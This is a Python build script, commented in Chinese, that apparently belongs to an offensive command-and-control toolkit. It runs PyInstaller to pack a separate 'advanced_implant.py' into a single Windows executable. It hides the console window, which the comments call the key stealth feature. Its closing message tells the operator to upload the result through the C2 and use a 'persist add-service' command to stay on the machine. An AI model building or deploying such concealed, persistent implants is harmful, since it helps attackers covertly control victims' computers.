import subprocess
import sys
from pathlib import Path

def build():
    """
    使用 PyInstaller 将 advanced_implant.py 打包成一个独立的 Windows EXE 文件。
    """
    implant_script = Path(__file__).parent / "advanced_implant.py"
    if not implant_script.exists():
        print(f"[-] 错误: 植入物脚本 '{implant_script}' 未找到。请确保此脚本与 build_exe.py 在同一目录下。")
        sys.exit(1)

    print("[*] 正在开始构建 EXE 植入物...")
    print(f"[*] 源文件: {implant_script}")

    # PyInstaller 参数
    # --onefile: 打包成单一 EXE 文件
    # --noconsole: 运行时不显示控制台窗口 (关键的隐身功能)
    # --name: 指定输出的 EXE 文件名
    # --clean: 在构建前清理 PyInstaller 缓存
    command = [
        "pyinstaller",
        "--onefile",
        "--noconsole",
        "--name", "implant",
        "--clean",
        str(implant_script)
    ]

    print(f"[*] 正在执行 PyInstaller 命令: {' '.join(command)}")

    try:
        process = subprocess.Popen(command, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, encoding='utf-8')
        
        while True:
            output = process.stdout.readline()
            if output == '' and process.poll() is not None:
                break
            if output:
                print(f"   [PyInstaller] {output.strip()}")

        if process.returncode == 0:
            output_path = Path("dist/implant.exe")
            print("\n[+] 构建成功！")
            print(f"[+] EXE 植入物已生成于: {output_path.resolve()}")
            print("[*] 您现在可以在 C2 中上传此文件，并使用 'persist add-service' 来创建持久化。")
        else:
            print("\n[-] 构建失败。请检查上面的 PyInstaller 输出以获取详细错误信息。")
            sys.exit(1)

    except FileNotFoundError:
        print("[-] 错误: 'pyinstaller' 命令未找到。")
        print("[*] 请确保您已经通过 'pip install pyinstaller' 安装了它，并且它在您的系统 PATH 中。")
        sys.exit(1)
    except Exception as e:
        print(f"[-] 构建过程中发生未知错误: {e}")
        sys.exit(1)

if __name__ == "__main__":
    build()



